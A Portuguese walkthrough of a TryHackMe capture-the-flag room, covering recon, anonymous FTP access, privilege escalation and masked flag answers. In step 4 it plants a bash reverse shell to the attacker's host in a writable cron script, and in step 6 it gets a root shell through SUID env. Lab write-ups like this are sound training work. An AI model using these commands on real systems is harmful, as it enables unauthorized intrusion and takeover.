# Anonymous

Sala: [Anonymous](https://tryhackme.com/room/anonymous) · Categoria: Challenge

## Reconhecimento

1. Inicie a Lab Machine e use a Kali na VPN. Rode `nmap -sC -sV -p- IP` e conte as portas abertas. Identifique FTP em 21 e SMB em 139/445.
2. Liste os compartilhamentos com `smbclient -NL //IP` e anote o nome do compartilhamento de imagens. Se quiser, examine o conteúdo com `smbclient -N //IP/NOME`.

## Acesso inicial

3. Entre no FTP com o usuário `anonymous`. A pasta `scripts` contém `clean.sh`, uma nota e um log. Baixe os arquivos e verifique que o script é executado periodicamente e aceita escrita.
4. Acrescente a `clean.sh` uma linha de shell reverso apontando para o IP da Kali e uma porta de escuta. Por exemplo, `bash -i >& /dev/tcp/IP_KALI/1337 0>&1`. Deixe `nc -nlvp 1337` ouvindo e envie o script por FTP com `put clean.sh`.
5. Quando o script agendado executar, examine o diretório pessoal de `namelessone` e leia `user.txt`.

## Elevação de privilégios

6. Enumere arquivos SUID com `find / -perm -4000 2>/dev/null`. O binário `/usr/bin/env` pode iniciar um shell com os privilégios do proprietário: `/usr/bin/env /bin/sh -p`.
7. Confirme o usuário com `id`, leia `/root/root.txt` e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | Q1 - número de portas | `...` |
| - | 2 | Q2 - serviço | `f...` |
| - | 3 | Q3 - serviço | `s...` |
| - | 4 | Q4 - compartilhamento | `pi...` |
| - | 5 | Q5 - flag do usuário | `90d...` |
| - | 6 | Q6 - flag de root | `4d9...` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
